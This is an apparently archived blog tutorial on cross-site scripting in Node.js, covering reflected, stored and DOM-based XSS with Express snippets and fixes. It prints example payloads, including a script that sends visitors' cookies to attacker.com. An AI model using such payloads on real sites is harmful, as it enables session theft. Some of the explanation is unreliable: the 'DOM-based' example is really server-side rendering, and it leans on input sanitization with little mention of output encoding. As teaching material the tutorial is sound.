# XSS in nodejs application

- **Source URL:** https://abd0hrz.medium.com/xss-in-nodejs-application-3cba983c4f8?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20230206235325/https://abd0hrz.medium.com/xss-in-nodejs-application-3cba983c4f8
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/1423 (id 1423)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# XSS in nodejs application

# Table Of Contents

- Introduction
- Types of XSS Attacks
- Reflected XSS
- Stored XSS
- DOM-based XSS
- Preventing XSS Attacks in Node.js

# Introduction

Cross-site scripting (XSS) is a type of vulnerability that allows attackers to inject malicious code into a website. This can be used to steal user data, deface a website, or perform other malicious actions. In this article, we’ll take a look at XSS attacks in Node.js, including the different types of XSS attacks and how to prevent them.

# Types of XSS Attacks

There are three main types of XSS attacks: reflected, stored, and DOM-based XSS.

# Reflected XSS

Reflected XSS attacks occur when an attacker injects malicious code into a website through a URL. The malicious code is then executed when the victim clicks on the URL. For example, an attacker might create a special link that includes malicious code, and then send that link to the victim in an email or on social media. When the victim clicks on the link, the code is executed on their browser.

Here’s an example of vulnerable code in Node.js that is susceptible to reflected XSS attacks:

```
app.get('/search', (req, res) => {
  const query = req.query.q;
  const results = database.search(query);
  res.render('search-results', { results });
});
```
In this code, if the `query` parameter is not properly sanitized, an attacker could supply a malicious value for the `q` parameter that would be executed on the user's browser. For example, an attacker might craft a special URL that includes the following code as the `q` parameter:

`http://www.example.com/search?q=<script>alert('XSS')</script>`
When the victim clicks on this link, the code `<script>alert('XSS')</script>` is executed on their browser, causing an alert box to pop up with the message "XSS".

# Stored XSS

Stored XSS attacks occur when an attacker injects malicious code into a website’s database. The code is then executed when a victim views a page on the website that retrieves data from the database. For example, an attacker might inject malicious code into a website’s comments section, and then wait for a victim to view the comments. When the victim views the comments, the code is executed on their browser.

Here’s an example of vulnerable code in Node.js that is susceptible to stored XSS attacks:

```
app.post('/comment', (req, res) => {
  const user = req.user;
  const comment = req.body.comment;
  database.addComment(user, comment);
  res.redirect('/post/' + req.body.postId);
})
```
In this code, if the `comment` parameter is not properly sanitized, an attacker could supply a malicious value for the `comment` parameter that would be executed on the user's browser when they view the post. For example, an attacker might supply the following code as the `comment` parameter:

`<script>document.location="http://attacker.com/steal-cookie.php?"+document.cookie</script>`
When a victim views the post, the code is executed on their browser and their cookies are sent to the attacker’s website.

# DOM-based XSS

DOM-based XSS attacks occur when an attacker manipulates a website’s Document Object Model (DOM) to execute malicious code. The code is executed on the victim’s browser when they visit the website. For example, an attacker might manipulate a website’s JavaScript code to include malicious code that is executed when a victim views the website.

Here’s an example of vulnerable code in Node.js that is susceptible to DOM-based XSS attacks:

```
app.get('/', (req, res) => {
  const user = req.user;
  res.render('home', { user });
});
```
In this code, if the `user` object is not properly sanitized, an attacker could manipulate its properties to include malicious code that is executed on the user's browser. For example, an attacker might manipulate the `user` object to include the following code:

```
{
  username: 'attacker',
  avatar: '<img src="x" onerror="alert(\'XSS\')">'
}
```
When the victim views the homepage, the code `<img src="x" onerror="alert('XSS')">` is executed on their browser, causing an alert box to pop up with the message "XSS".

# Preventing XSS Attacks in Node.js

To prevent XSS attacks in your Node.js application, you should always **sanitize** user input to remove *any potentially malicious code*. This can be done using a library like xss-clean or by implementing your own sanitization function.

Here are some examples of how you can update the vulnerable code examples from earlier to prevent XSS attacks:

```
// Reflected XSS
app.get('/search', (req, res) => {
  const query = sanitizeInput(req.query.q);
  const results = database.search(query);
  res.render('search-results', { results });
});
// Stored XSS
app.post('/comment', (req, res) => {
  const user = req.user;
  const comment = sanitizeInput(req.body.comment);
  database.addComment(user, comment);
  res.redirect('/post/' + req.body.postId);
});
// DOM-based XSS
app.get('/', (req, res) => {
  const user = sanitizeObject(req.user);
  res.render('home', { user });
});
```
In these examples, the `sanitizeInput()` and `sanitizeObject()` functions would remove any potentially malicious code from the user input before it is used in the application. This can help to prevent attackers from being able to inject malicious code into the application.

Overall, XSS attacks are a serious threat to web applications, and it’s important to take steps to prevent them. By sanitizing user input and following best practices for web security, you can help to protect your Node.js application from XSS attacks.
